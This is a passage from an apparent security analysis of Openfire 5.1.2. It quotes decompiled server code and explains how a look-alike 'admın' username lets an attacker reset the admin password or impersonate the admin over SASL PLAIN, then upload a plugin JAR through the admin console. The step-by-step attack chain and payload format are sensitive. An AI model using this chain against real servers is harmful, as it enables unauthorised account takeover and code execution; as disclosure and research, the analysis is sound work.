                Element iqElement = packet.getChildElement();
                if (iqElement.element("remove") == null) {
                    String password = null;
                    String email = null;
                    String name = null;
                    Element formElement = iqElement.element("x");
                    if (formElement != null) {
                        DataForm registrationForm = new DataForm(formElement);
                        List<String> values = registrationForm.getField("username").getValues();
                        username = !values.isEmpty() ? values.get(0) : " ";
                        FormField field2 = registrationForm.getField("password");
                        if (field2 != null) {
                            List<String> values2 = field2.getValues();
                            password = !values2.isEmpty() ? values2.get(0) : " ";
                        }
                        FormField field3 = registrationForm.getField("email");
                        if (field3 != null) {
                            List<String> values3 = field3.getValues();
                            email = !values3.isEmpty() ? values3.get(0) : " ";
                        }
                        FormField field4 = registrationForm.getField("name");
                        if (field4 != null) {
                            List<String> values4 = field4.getValues();
                            name = !values4.isEmpty() ? values4.get(0) : " ";
                        }
                    } else {
                        username = iqElement.elementText("username");
                        password = iqElement.elementText("password");
                        email = iqElement.elementText("email");
                        name = iqElement.elementText("name");
                    }
                    if (email != null && email.matches("\\s*")) {
                        email = null;
                    }
                    if (name != null && name.matches("\\s*")) {
                        name = null;
                    }
                    if (username != null) {
                        Stringprep.nodeprep(username);
                    }
                    if (session.isAuthenticated()) {
                        boolean onlyPassword = false;
                        if (iqElement.elements().size() == 2 && iqElement.element("username") != null && iqElement.element("password") != null) {
                            onlyPassword = true;
                        }
                        if (password != null && !canChangePassword) {
                            IQ reply3 = IQ.createResultIQ(packet);
                            reply3.setChildElement(packet.getChildElement().createCopy());
                            reply3.setError(PacketError.Condition.forbidden);
                            return reply3;
                        }
                        if (!onlyPassword && !registrationEnabled) {
                            IQ reply4 = IQ.createResultIQ(packet);
                            reply4.setChildElement(packet.getChildElement().createCopy());
                            reply4.setError(PacketError.Condition.forbidden);
                            return reply4;
                        }
                        User user2 = this.userManager.getUser(session.getUsername());
                        if (user2.getUsername().equalsIgnoreCase(username)) {
                            if (password != null && !password.trim().isEmpty()) {
                                user2.setPassword(password);
                            }
                            if (!onlyPassword) {
                                user2.setEmail(email);
                            }
                            newUser = user2;
                        } else {
                            if (password == null || password.trim().isEmpty()) {
                                IQ reply5 = IQ.createResultIQ(packet);
                                reply5.setChildElement(packet.getChildElement().createCopy());
                                reply5.setError(PacketError.Condition.not_acceptable);
                                return reply5;
                            }
                            newUser = this.userManager.createUser(username, password, null, email);
                        }
                    } else {
                        if (!registrationEnabled) {
                            IQ reply6 = IQ.createResultIQ(packet);
                            reply6.setChildElement(packet.getChildElement().createCopy());
                            reply6.setError(PacketError.Condition.forbidden);
                            return reply6;
                        }
                        if (password == null || password.trim().isEmpty()) {
                            IQ reply7 = IQ.createResultIQ(packet);
                            reply7.setChildElement(packet.getChildElement().createCopy());
                            reply7.setError(PacketError.Condition.not_acceptable);
                            return reply7;
                        }
                        newUser = this.userManager.createUser(username, password, name, email);
                    }
                    if (newUser != null && name != null && !name.equals(newUser.getName())) {
                        newUser.setName(name);
                    }
                    reply = IQ.createResultIQ(packet);
                } else if (!registrationEnabled) {
                    reply = IQ.createResultIQ(packet);
                    reply.setChildElement(packet.getChildElement().createCopy());
                    reply.setError(PacketError.Condition.forbidden);
                } else {
                    if (!session.isAuthenticated()) {
                        throw new UnauthorizedException();
                    }
                    User user3 = this.userManager.getUser(session.getUsername());
                    this.userManager.deleteUser(user3);
                    this.rosterManager.deleteRoster(session.getAddress());
                    GroupManager.getInstance().deleteUser(user3);
                    IQ reply8 = IQ.createResultIQ(packet);
                    session.process(reply8);
                    Thread.sleep(10L);
                    StreamError error = new StreamError(StreamError.Condition.not_authorized);
                    for (ClientSession sess : this.sessionManager.getSessions(XMPPServer.getInstance().createJID(user3.getUsername(), null))) {
                        sess.close(error);
                    }
                    reply = null;
                }
            } catch (IllegalArgumentException e2) {
                reply = IQ.createResultIQ(packet);
                reply.setChildElement(packet.getChildElement().createCopy());
                reply.setError(PacketError.Condition.not_acceptable);
                Log.warn(e2.getMessage(), e2);
            } catch (UnsupportedOperationException e3) {
                reply = IQ.createResultIQ(packet);
                reply.setChildElement(packet.getChildElement().createCopy());
                reply.setError(PacketError.Condition.not_allowed);
            } catch (UserAlreadyExistsException e4) {
                reply = IQ.createResultIQ(packet);
                reply.setChildElement(packet.getChildElement().createCopy());
                reply.setError(PacketError.Condition.conflict);
            } catch (UserNotFoundException e5) {
                reply = IQ.createResultIQ(packet);
                reply.setChildElement(packet.getChildElement().createCopy());
                reply.setError(PacketError.Condition.bad_request);
            } catch (StringprepException e6) {
                reply = IQ.createResultIQ(packet);
                reply.setChildElement(packet.getChildElement().createCopy());
                reply.setError(PacketError.Condition.jid_malformed);
            } catch (Exception e7) {
                reply = IQ.createResultIQ(packet);
                reply.setChildElement(packet.getChildElement().createCopy());
                reply.setError(PacketError.Condition.internal_server_error);
                Log.error(e7.getMessage(), e7);
            }
        }
        if (reply == null) {
            return null;
        }
        session.process(reply);
        return null;
```

The first request supplies `<username>admın</username>` and a random password chosen by Mallory. `session.isAuthenticated()` is false, `registrationEnabled` is true, and the password is nonempty, so `createUser(username, password, name, email)` runs and a success IQ is sent. The second request supplies `<username>admin</username>` and a new password from the bound session. Now `session.isAuthenticated()` is true, `onlyPassword` is true, `canChangePassword` is true, and `getUser(session.getUsername())` resolves the real `admin`. `user2.getUsername().equalsIgnoreCase(username)` is true, so `user2.setPassword(password)` executes without requiring the old administrator password. Disabling password changes would take the earlier forbidden branch.

`createUser` runs the final account key through libidn `nodeprep` before passing it to the provider.

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/openfire/user/UserManager.java`, generated lines 102–128 (JADX 1.5.6, bounded exact excerpt).**

```java
    public User createUser(String username, String password, String name, String email) throws UserAlreadyExistsException {
        if (provider.isReadOnly()) {
            throw new UnsupportedOperationException("User provider is read-only.");
        }
        if (username == null || username.isEmpty()) {
            throw new IllegalArgumentException("Null or empty username.");
        }
        if (password == null || password.isEmpty()) {
            throw new IllegalArgumentException("Null or empty password.");
        }
        try {
            username = Stringprep.nodeprep(username);
            if (provider.isNameRequired() && (name == null || name.matches("\\s*"))) {
                throw new IllegalArgumentException("Invalid or empty name specified with provider that requires name. User: " + username + " Name: " + name);
            }
            if (provider.isEmailRequired() && !StringUtils.isValidEmailAddress(email)) {
                throw new IllegalArgumentException("Invalid or empty email address specified with provider that requires email address. User: " + username + " Email: " + email);
            }
            User user = provider.createUser(username, password, name, email);
            this.userCache.put(username, user);
            Map<String, Object> params = Collections.emptyMap();
            UserEventDispatcher.dispatchEvent(user, UserEventDispatcher.EventType.user_created, params);
            return user;
        } catch (StringprepException se) {
            throw new IllegalArgumentException("Invalid username: " + username, se);
        }
    }
```

**`../../extracted/openfire/lib/libidn-1.35.jar` → `gnu/inet/encoding/Stringprep.java`, generated lines 53–85 (JADX 1.5.6, bounded exact excerpt).**

```java
    public static String nodeprep(String str) throws StringprepException, NullPointerException {
        return nodeprep(str, false);
    }

    public static String nodeprep(String str, boolean z) throws StringprepException, NullPointerException {
        if (str == null) {
            throw new NullPointerException();
        }
        RangeSet.Range rangeCreateTextRange = RangeSet.createTextRange(str);
        if (onlyPassThrough(NODEPREP_PASSTHROUGH_RANGES, rangeCreateTextRange)) {
            return str;
        }
        if (!z && RANGE_A1.containsAnyCodePoint(str, rangeCreateTextRange)) {
            throw new StringprepException(StringprepException.CONTAINS_UNASSIGNED);
        }
        StringBuilder sb = new StringBuilder(str);
        filter(sb, RANGE_B1);
        map(sb, RFC3454.B2search, RFC3454.B2replace);
        StringBuilder sb2 = new StringBuilder(NFKC.normalizeNFKC(sb.toString()));
        RangeSet.Range rangeCreateTextRange2 = RangeSet.createTextRange(sb2);
        if (RANGE_C3_TO_C8_C11_12_21_22_NP_PROHIB.containsAnyCodePoint(sb2, rangeCreateTextRange2)) {
            throw new StringprepException(StringprepException.CONTAINS_PROHIBITED);
        }
        boolean zContainsAnyCodePoint = RANGE_D1.containsAnyCodePoint(sb2, rangeCreateTextRange2);
        boolean zContainsAnyCodePoint2 = RANGE_D2.containsAnyCodePoint(sb2, rangeCreateTextRange2);
        if (zContainsAnyCodePoint && zContainsAnyCodePoint2) {
            throw new StringprepException(StringprepException.BIDI_BOTHRAL);
        }
        if (zContainsAnyCodePoint && (!RANGE_D1.contains(sb2.charAt(0)) || !RANGE_D1.contains(sb2.charAt(sb2.length() - 1)))) {
            throw new StringprepException(StringprepException.BIDI_LTRAL);
        }
        return sb2.toString();
    }
```

An independent Java check with this libidn 1.35 JAR found `nodeprep("admın") == "admın"`, while Java `"admın".equals("admin")` was false and `"admin".equalsIgnoreCase("admın")` was true. The bug is a conflict between two identity equivalence rules; the names are not merged during storage.

#### 3.2 SASL checks one password, then authorizes another account

The script sends a Base64 encoding of UTF-8 `admin\0admın\0<registration password>` as its PLAIN payload. The first field is requested `authzid`; the second is password-checked `authcid`. The following function passes them separately to the password and authorization callbacks.

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/openfire/sasl/SaslServerPlainImpl.java`, generated lines 36–83 (JADX 1.5.6, bounded exact excerpt).**

```java
    public byte[] evaluateResponse(byte[] response) throws SaslException {
        if (this.completed) {
            throw new IllegalStateException("PLAIN authentication already completed");
        }
        if (this.aborted) {
            throw new IllegalStateException("PLAIN authentication previously aborted due to error");
        }
        try {
            if (response.length != 0) {
                String data = new String(response, StandardCharsets.UTF_8);
                StringTokenizer tokens = new StringTokenizer(data, "\u0000");
                if (tokens.countTokens() > 2) {
                    this.authzid = tokens.nextToken();
                    this.authcid = tokens.nextToken();
                } else {
                    this.authcid = tokens.nextToken();
                    this.authzid = AuthorizationManager.map(this.authcid);
                }
                this.password = tokens.nextToken();
                Callback nameCallback = new NameCallback("PLAIN authentication ID: ", this.authcid);
                VerifyPasswordCallback vpcb = new VerifyPasswordCallback(this.password.toCharArray());
                this.cbh.handle(new Callback[]{nameCallback, vpcb});
                if (vpcb.getVerified()) {
                    vpcb.clearPassword();
                    Callback authorizeCallback = new AuthorizeCallback(this.authcid, this.authzid);
                    this.cbh.handle(new Callback[]{authorizeCallback});
                    if (authorizeCallback.isAuthorized()) {
                        this.authzid = authorizeCallback.getAuthorizedID();
                        this.completed = true;
                        return null;
                    }
                    this.completed = true;
                    this.authzid = null;
                    throw new SaslException("PLAIN: user not authorized: " + this.authcid);
                }
                throw new SaslException("PLAIN: user not authorized: " + this.authcid);
            }
            int i = this.counter;
            this.counter = i + 1;
            if (i > 1) {
                throw new SaslException("PLAIN expects a response");
            }
            return null;
        } catch (IOException | NoSuchElementException | UnsupportedCallbackException e) {
            this.aborted = true;
            throw new SaslException("PLAIN authentication failed for: " + this.authzid, e);
        }
    }
```

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/openfire/net/XMPPCallbackHandler.java`, generated lines 25–77 (JADX 1.5.6, bounded exact excerpt).**

```java
    public void handle(Callback[] callbacks) throws UnsupportedCallbackException, IOException {
        String name = null;
        for (Callback callback : callbacks) {
            if (callback instanceof RealmCallback) {
                ((RealmCallback) callback).setText(XMPPServer.getInstance().getServerInfo().getXMPPDomain());
            } else if (callback instanceof NameCallback) {
                name = ((NameCallback) callback).getName();
                if (name == null) {
                    name = ((NameCallback) callback).getDefaultName();
                }
                Log.trace("NameCallback: {}", name);
            } else if (callback instanceof PasswordCallback) {
                try {
                    ((PasswordCallback) callback).setPassword(AuthFactory.getPassword(name).toCharArray());
                    Log.trace("PasswordCallback");
                } catch (UnsupportedOperationException | UserNotFoundException e) {
                    throw new IOException(e.toString());
                }
            } else if (callback instanceof VerifyPasswordCallback) {
                Log.trace("VerifyPasswordCallback");
                VerifyPasswordCallback vpcb = (VerifyPasswordCallback) callback;
                try {
                    AuthToken at = AuthFactory.authenticate(name, new String(vpcb.getPassword()));
                    vpcb.setVerified(at != null);
                } catch (Exception e2) {
                    vpcb.setVerified(false);
                }
            } else if (callback instanceof AuthorizeCallback) {
                Log.trace("AuthorizeCallback");
                AuthorizeCallback authCallback = (AuthorizeCallback) callback;
                String authcid = authCallback.getAuthenticationID();
                String authzid = authCallback.getAuthorizationID();
                if (authzid != null && authzid.contains("@")) {
                    authzid = authzid.substring(0, authzid.lastIndexOf("@"));
                }
                if (authcid.equals(authzid)) {
                    authzid = AuthorizationManager.map(authcid);
                    Log.trace("No username requested, using {}", authzid);
                }
                if (AuthorizationManager.authorize(authzid, authcid)) {
                    Log.trace("{} authorized to {}", authcid, authzid);
                    authCallback.setAuthorized(true);
                    authCallback.setAuthorizedID(authzid);
                } else {
                    Log.trace("{} not authorized to {}", authcid, authzid);
                    authCallback.setAuthorized(false);
                }
            } else {
                Log.debug("Unsupported callback: {}" + callback.getClass().getSimpleName());
                throw new UnsupportedCallbackException(callback, "Unrecognized Callback");
            }
        }
    }
```

`VerifyPasswordCallback` calls `AuthFactory.authenticate` with `name=admın` and Mallory’s chosen password; successful verification does not check the admin password. `AuthorizeCallback` keeps distinct `authcid=admın` and `authzid=admin`. They fail the exact equality mapping branch, then call `AuthorizationManager.authorize(admin, admın)`. On success the callback’s authorized ID is `admin`, and PLAIN succeeds.

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/openfire/auth/DefaultAuthorizationPolicy.java`, generated lines 13–79 (JADX 1.5.6, bounded exact excerpt).**

```java
    public static final SystemProperty<Boolean> IGNORE_CASE = SystemProperty.Builder.ofType(Boolean.class).setKey("xmpp.auth.ignorecase").setDefaultValue(true).setDynamic(true).build();

    @Override // org.jivesoftware.openfire.auth.AuthorizationPolicy
    public boolean authorize(String authzid, String authcid) {
        boolean authorized = false;
        String authzUser = authzid;
        String authzRealm = null;
        String authcUser = authcid;
        String authcRealm = null;
        if (authzid.contains("@")) {
            authzUser = authzid.substring(0, authzid.lastIndexOf("@"));
            authzRealm = authzid.substring(authzid.lastIndexOf("@") + 1);
        }
        if (authcid.contains("@")) {
            authcUser = authcid.substring(0, authcid.lastIndexOf("@"));
            authcRealm = authcid.substring(authcid.lastIndexOf("@") + 1);
        }
        if ((!SASLAuthentication.PROXY_AUTH.getValue().booleanValue() || !AdminManager.getInstance().isUserAdmin(authcUser, true)) && !authzUser.equals(authcUser)) {
            if (IGNORE_CASE.getValue().booleanValue()) {
                if (!authzUser.equalsIgnoreCase(authcUser)) {
                    Log.debug("Authorization username {} doesn't match authentication username {}", authzUser, authcUser);
                    return false;
                }
            } else {
                Log.debug("Authorization username {} doesn't match authentication username {}", authzUser, authcUser);
                return false;
            }
        }
        Log.debug("Checking authcRealm");
        if (authcRealm != null) {
            if (authcRealm.equals(XMPPServerInfo.XMPP_DOMAIN.getValue())) {
                Log.trace("authcRealm = {}", XMPPServerInfo.XMPP_DOMAIN.getKey());
                authorized = true;
            } else if (authcRealm.equals(SASLAuthentication.REALM.getValue())) {
                Log.trace("authcRealm = sasl.realm");
                authorized = true;
            } else {
                for (String realm : SASLAuthentication.APPROVED_REALMS.getValue()) {
                    if (authcRealm.equals(realm)) {
                        Log.trace("authcRealm = {} which is approved", realm);
                        authorized = true;
                    } else {
                        Log.trace("authcRealm != {} which is approved", realm);
                    }
                }
            }
        } else {
            authorized = true;
        }
        if (!authorized) {
            return false;
        }
        boolean authorized2 = false;
        Log.debug("Checking authzRealm");
        if (authzRealm != null) {
            if (authzRealm.equals(XMPPServerInfo.XMPP_DOMAIN.getValue())) {
                Log.trace("authcRealm = {}", XMPPServerInfo.XMPP_DOMAIN.getKey());
                authorized2 = true;
            } else if (authcRealm != null && authcRealm.equals(authzRealm)) {
                Log.trace("DefaultAuthorizationPolicy: authcRealm = {} which is approved", authcRealm);
                authorized2 = true;
            }
        } else {
            authorized2 = true;
        }
        return authorized2;
    }
```

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/openfire/auth/AuthorizationManager.java`, generated lines 76–100 (JADX 1.5.6, bounded exact excerpt).**

```java
    public static boolean authorize(String authzid, String authcid) {
        for (AuthorizationPolicy ap : authorizationPolicies) {
            Log.trace("Trying if AuthorizationPolicy {} authorizes {} to act as {}", new Object[]{ap.name(), authcid, authzid});
            if (ap.authorize(authzid, authcid)) {
                try {
                    UserManager.getUserProvider().loadUser(authzid);
                    return true;
                } catch (UserNotFoundException nfe) {
                    Log.debug("User {} not found ", authzid, nfe);
                    if (!JiveGlobals.getBooleanProperty("xmpp.auth.autoadd", false) || UserManager.getUserProvider().isReadOnly() || UserManager.getUserProvider().isNameRequired() || UserManager.getUserProvider().isEmailRequired()) {
                        return false;
                    }
                    try {
                        UserManager.getInstance().createUser(authzid, StringUtils.randomString(8), null, null);
                        Log.info("AuthorizationManager: User {} created.", authzid);
                        return true;
                    } catch (UserAlreadyExistsException uaee) {
                        Log.error("AuthorizationManager: User {} already exists while attempting to add user.", authzid, uaee);
                        return false;
                    }
                }
            }
        }
        return false;
    }
```

With default `IGNORE_CASE=true` and no realms, `authzUser.equals(authcUser)` is false while `authzUser.equalsIgnoreCase(authcUser)` is true. The mismatch rejection branch is skipped. Both realm checks set their result true because both realms are null, so the policy returns true. `AuthorizationManager` also requires `loadUser("admin")` to succeed; the existing admin account satisfies that guard in the lab. This does not authorize an arbitrary nonexistent username. With `xmpp.auth.ignorecase=false`, and absent another permissive policy, this comparison path returns false.

The session code below shows how the auth token establishes the JID and why later `getUsername()` returns its node. The recorded bind result `admin@192.168.247.128/laboris` independently confirms the effect in the VM.

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/openfire/session/LocalClientSession.java`, generated lines 342–367 (JADX 1.5.6, bounded exact excerpt).**

```java
    public String getUsername() throws UserNotFoundException {
        if (this.authToken == null) {
            throw new UserNotFoundException();
        }
        return getAddress().getNode();
    }

    public void setAuthToken(AuthToken auth) {
        this.authToken = auth;
    }

    public void setAuthToken(AuthToken auth, @Nonnull String resource) {
        JID jid;
        if (auth.isAnonymous()) {
            jid = new JID(resource, getServerName(), resource);
        } else {
            jid = new JID(auth.getUsername(), getServerName(), resource);
        }
        setAddress(jid);
        this.authToken = auth;
        setStatus(Session.Status.AUTHENTICATED);
        if (!auth.isAnonymous()) {
            setDefaultList(PrivacyListManager.getInstance().getDefaultPrivacyList(auth.getUsername()));
        }
        this.sessionManager.addSession(this);
    }
```

#### 3.3 HTTP administrator login and plugin execution

The packaged `web.xml` applies the `AuthCheck` filter to `*.jsp`.

**`../../extracted/openfire/plugins/admin/webapp/WEB-INF/web.xml`, lines 68–71 (packaged original text).**

```xml
    <filter-mapping>
        <filter-name>AuthCheck</filter-name>
        <url-pattern>*.jsp</url-pattern>
    </filter-mapping>
```

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/admin/AuthCheckFilter.java`, generated lines 142–177 (JADX 1.5.6, bounded exact excerpt).**

```java
    public void doFilter(ServletRequest req, ServletResponse res, FilterChain chain) throws ServletException, IOException {
        HttpServletRequest request = (HttpServletRequest) req;
        HttpServletResponse response = (HttpServletResponse) res;
        response.setHeader("X-Frame-Options", JiveGlobals.getProperty("adminConsole.frame-options", "SAMEORIGIN"));
        String loginPage = this.defaultLoginPage;
        if (loginPage == null) {
            loginPage = request.getContextPath() + (AuthFactory.isOneTimeAccessTokenEnabled() ? "/loginToken.jsp" : "/login.jsp");
        }
        String url = request.getRequestURI().substring(1);
        if (url.startsWith("plugins/")) {
            url = url.substring("plugins/".length());
        }
        boolean doExclude = false;
        for (String exclude : excludes) {
            if (testURLPassesExclude(url, exclude)) {
                doExclude = true;
                break;
            }
        }
        if ((!doExclude || IP_ACCESS_IGNORE_EXCLUDES.getValue().booleanValue()) && (!passesBlocklist(req) || !passesAllowList(req))) {
            response.sendError(403);
            return;
        }
        if (!doExclude) {
            WebManager manager = new WebManager();
            manager.init(request, response, request.getSession(), this.context);
            boolean haveOneTimeToken = manager.getAuthToken() instanceof AuthToken.OneTimeAuthToken;
            User loggedUser = manager.getUser();
            boolean loggedAdmin = loggedUser == null ? false : this.adminManager.isUserAdmin(loggedUser.getUsername(), true);
            if (!haveOneTimeToken && !loggedAdmin && !authUserFromRequest(request)) {
                response.sendRedirect(getRedirectURL(request, loginPage, null));
                return;
            }
        }
        chain.doFilter(req, res);
    }
```

An unauthenticated request for `/plugin-admin.jsp` is therefore redirected by the filter; the independent raw 302 control appears in Section 4. After the real `admin` password has changed, the script submits `username=admin`, the new password, and matching CSRF cookie and field to the HTTP login. The generated JSP checks admin status, calls `AuthFactory.authenticate`, and puts the token in the session. This is a bounded continuous excerpt from the generated JSP; its HTML template and other authentication modes are outside the excerpt.

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/openfire/admin/login_jsp.java`, generated lines 220–266 (JADX 1.5.6, bounded exact excerpt).**

```java
                String username = ParamUtils.getParameter(request, "username");
                String password = ParamUtils.getParameter(request, "password");
                String url = StringUtils.escapeHTMLTags(ParamUtils.getParameter(request, "url"));
                String secret = ParamUtils.getParameter(request, "secret");
                String nodeID = ParamUtils.getParameter(request, "nodeID");
                ParamUtils.getParameter(request, "nonce");
                AuthToken authToken = null;
                Map<String, String> errors = new HashMap<>();
                boolean login = ParamUtils.getBooleanParameter(request, "login");
                Cookie csrfCookie = CookieUtils.getCookie(request, "csrf");
                String csrfParam = ParamUtils.getParameter(request, "csrf");
                if (login && (csrfCookie == null || csrfParam == null || !csrfCookie.getValue().equals(csrfParam))) {
                    login = false;
                    errors.put("csrf", "CSRF Failure!");
                }
                String csrfParam2 = StringUtils.randomString(15);
                CookieUtils.setCookie(request, response, "csrf", csrfParam2, -1);
                pageContext.setAttribute("csrf", csrfParam2);
                if (login) {
                    String loginUsername = username;
                    if (loginUsername != null) {
                        loginUsername = JID.escapeNode(loginUsername);
                    }
                    try {
                        if (secret != null && nodeID != null) {
                            if (!StringUtils.hash(AdminConsolePlugin.secret).equals(secret) || !ClusterManager.isClusterMember(Base64.getUrlDecoder().decode(nodeID))) {
                                throw new UnauthorizedException("SSO failed. Invalid secret or node ID was provided");
                            }
                            authToken = AuthToken.generateUserToken(loginUsername);
                        } else if (loginUsername == null) {
                            errors.put("unauthorized", LocaleUtils.getLocalizedString("login.failed.unauthorized"));
                        } else {
                            if (LoginLimitManager.getInstance().hasHitConnectionLimit(loginUsername, request.getRemoteAddr())) {
                                throw new UnauthorizedException("User '" + loginUsername + "' or address '" + request.getRemoteAddr() + "' has his login attempt limit.");
                            }
                            if (!AdminManager.getInstance().isUserAdmin(loginUsername, true)) {
                                throw new UnauthorizedException("User '" + loginUsername + "' not allowed to login.");
                            }
                            authToken = AuthFactory.authenticate(loginUsername, password);
                            session = admin.invalidateSession();
                        }
                        if (errors.isEmpty()) {
                            LoginLimitManager.getInstance().recordSuccessfulAttempt(loginUsername, request.getRemoteAddr());
                            session.setAttribute("jive.admin.authToken", authToken);
                            response.sendRedirect(go(url));
                            _jspxFactory.releasePageContext(pageContext);
                            return;
```

The upload servlet is mapped to `/plugin-admin.jsp`, with upload enabled by default.

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/admin/servlet/PluginServlet.java`, generated lines 27–33 (JADX 1.5.6, bounded exact excerpt).**

```java
@WebServlet({"/plugin-admin.jsp"})
@MultipartConfig
public class PluginServlet extends HttpServlet {
    private static final Logger Log = LoggerFactory.getLogger(PluginServlet.class);
    public static final SystemProperty<Boolean> PLUGINS_UPLOAD_ENABLED = SystemProperty.Builder.ofType(Boolean.class).setKey("plugins.upload.enabled").setDefaultValue(true).setDynamic(true).build();
    public static final SystemProperty<Boolean> CONTENTTYPE_CHECK_ENABLED = SystemProperty.Builder.ofType(Boolean.class).setKey("plugins.upload.content-type-check.enabled").setDefaultValue(false).setDynamic(true).build();
    public static final SystemProperty<List<String>> EXPECTED_CONTENTTYPE = SystemProperty.Builder.ofType(List.class).setKey("plugins.upload.content-type-check.expected-value").setDefaultValue(List.of("application/x-java-archive", "application/java-archive")).setDynamic(true).buildList(String.class);
```

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/admin/servlet/PluginServlet.java`, generated lines 57–142 (JADX 1.5.6, bounded exact excerpt).**

```java
    protected void doPost(HttpServletRequest request, HttpServletResponse response) throws ServletException, IOException {
        doCommon(request, response);
        WebManager webManager = (WebManager) request.getAttribute("webManager");
        PluginManager pluginManager = (PluginManager) request.getAttribute("pluginManager");
        boolean uploadEnabled = ((Boolean) request.getAttribute("uploadEnabled")).booleanValue();
        String deletePlugin = ParamUtils.getParameter(request, "deleteplugin");
        String reloadPlugin = ParamUtils.getParameter(request, "reloadplugin");
        boolean uploadPlugin = request.getParameter("uploadplugin") != null;
        Cookie csrfCookie = CookieUtils.getCookie(request, "csrf");
        String csrfParam = ParamUtils.getParameter(request, "csrf");
        boolean csrfError = csrfCookie == null || csrfParam == null || !csrfCookie.getValue().equals(csrfParam);
        String newCsrfParam = StringUtils.randomString(15);
        CookieUtils.setCookie(request, response, "csrf", newCsrfParam, -1);
        request.setAttribute("csrf", newCsrfParam);
        if (csrfError) {
            response.sendRedirect("plugin-admin.jsp?csrfError=true");
            return;
        }
        if (deletePlugin != null) {
            pluginManager.deletePlugin(deletePlugin);
            webManager.logEvent("deleted plugin " + deletePlugin, null);
            response.sendRedirect("plugin-admin.jsp?deletesuccess=true");
            return;
        }
        if (reloadPlugin != null) {
            if (pluginManager.reloadPlugin(reloadPlugin)) {
                webManager.logEvent("reloaded plugin " + reloadPlugin, null);
                response.sendRedirect("plugin-admin.jsp?reloadsuccess=true");
                return;
            } else {
                response.sendRedirect("plugin-admin.jsp?reloadsuccess=false");
                return;
            }
        }
        if (uploadEnabled && uploadPlugin) {
            boolean installed = false;
            try {
                Part uploadedPlugin = request.getPart("uploadfile");
                String fileName = uploadedPlugin.getSubmittedFileName();
                String contentType = uploadedPlugin.getContentType();
                Log.debug("Uploaded plugin '{}' content type: '{}'.", fileName, contentType);
                if (fileName == null) {
                    Log.error("Ignoring uploaded file: No filename specified for file upload.");
                    response.sendRedirect("plugin-admin.jsp?uploadsuccess=false");
                    return;
                }
                if (CONTENTTYPE_CHECK_ENABLED.getValue().booleanValue() && EXPECTED_CONTENTTYPE.getValue().stream().noneMatch(v -> {
                    return v.equalsIgnoreCase(contentType);
                })) {
                    Log.error("Ignoring uploaded file: Content type '{}' of uploaded file '{}' does not match any of the expected content types: {}", new Object[]{contentType, fileName, String.join(", ", EXPECTED_CONTENTTYPE.getValue())});
                    response.sendRedirect("plugin-admin.jsp?uploadsuccess=false");
                    return;
                }
                try {
                    InputStream is = uploadedPlugin.getInputStream();
                    try {
                        installed = XMPPServer.getInstance().getPluginManager().installPlugin(is, fileName);
                        if (!installed) {
                            Log.error("Plugin manager failed to install plugin: " + fileName);
                        } else {
                            webManager.logEvent("uploaded plugin " + fileName, null);
                        }
                        if (is != null) {
                            is.close();
                        }
                    } catch (Throwable th) {
                        if (is != null) {
                            try {
                                is.close();
                            } catch (Throwable th2) {
                                th.addSuppressed(th2);
                            }
                        }
                        throw th;
                    }
                } catch (IOException e) {
                    Log.error("Unable to open file stream for uploaded file: " + fileName, e);
                    response.sendRedirect("plugin-admin.jsp?uploadsuccess=false");
                    return;
                }
            } catch (Exception e2) {
                Log.error("Unable to upload plugin file.", e2);
            }
            response.sendRedirect("plugin-admin.jsp?uploadsuccess=" + installed);
        }
    }
```

The script supplies `uploadplugin`, a `csrf` field matching the cookie, and a plugin JAR in `uploadfile`. The filter first requires the admin session. In the servlet, the CSRF check passes and `uploadEnabled && uploadPlugin` is true; it reads the upload and calls `installPlugin`. The script treats `uploadsuccess=true` in the final URL as POST acceptance. Neither the original POST bytes nor its original redirect response was preserved.

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/openfire/container/PluginManager.java`, generated lines 127–191 (JADX 1.5.6, bounded exact excerpt).**

```java
    public boolean installPlugin(InputStream in, String pluginFilename) {
        if (pluginFilename == null || pluginFilename.isEmpty()) {
            Log.error("Error installing plugin: pluginFilename was null or empty.");
            return false;
        }
        if (in == null) {
            Log.error("Error installing plugin '{}': Input stream was null.", pluginFilename);
            return false;
        }
        try {
            BufferedInputStream bin = new BufferedInputStream(in);
            try {
                boolean magicNumberCheckEnabled = JiveGlobals.getBooleanProperty("plugins.upload.magic-number-check.enabled", true);
                if (magicNumberCheckEnabled && !validMagicNumbers(bin)) {
                    Log.error("Error installing plugin '{}': This does not appear to be a JAR file (unable to find a magic byte match).", pluginFilename);
                    bin.close();
                    return false;
                }
                pluginFilename = Paths.get(pluginFilename, new String[0]).getFileName().toString();
                Path absolutePath = this.pluginDirectory.resolve(pluginFilename);
                Path partFile = this.pluginDirectory.resolve(pluginFilename + ".part");
                Files.copy(bin, partFile, StandardCopyOption.REPLACE_EXISTING);
                try {
                    JarFile pluginJar = new JarFile(partFile.toFile());
                    try {
                        boolean pluginXMLCheckEnabled = JiveGlobals.getBooleanProperty("plugins.upload.pluginxml-check.enabled", true);
                        if (pluginXMLCheckEnabled && pluginJar.getEntry("plugin.xml") == null) {
                            Log.error("Error installing plugin '{}': Unable to find 'plugin.xml' in archive.", pluginFilename);
                            Files.deleteIfExists(partFile);
                            pluginJar.close();
                            bin.close();
                            return false;
                        }
                        pluginJar.close();
                        Files.move(partFile, absolutePath, StandardCopyOption.REPLACE_EXISTING);
                        this.pluginMonitor.runNow(true);
                        bin.close();
                        return true;
                    } catch (Throwable th) {
                        try {
                            pluginJar.close();
                        } catch (Throwable th2) {
                            th.addSuppressed(th2);
                        }
                        throw th;
                    }
                } catch (ZipException e) {
                    Log.error("Error installing plugin '{}': Cannot parse file into a JAR format.", pluginFilename, e);
                    Files.deleteIfExists(partFile);
                    bin.close();
                    return false;
                }
            } catch (Throwable th3) {
                try {
                    bin.close();
                } catch (Throwable th4) {
                    th3.addSuppressed(th4);
                }
                throw th3;
            }
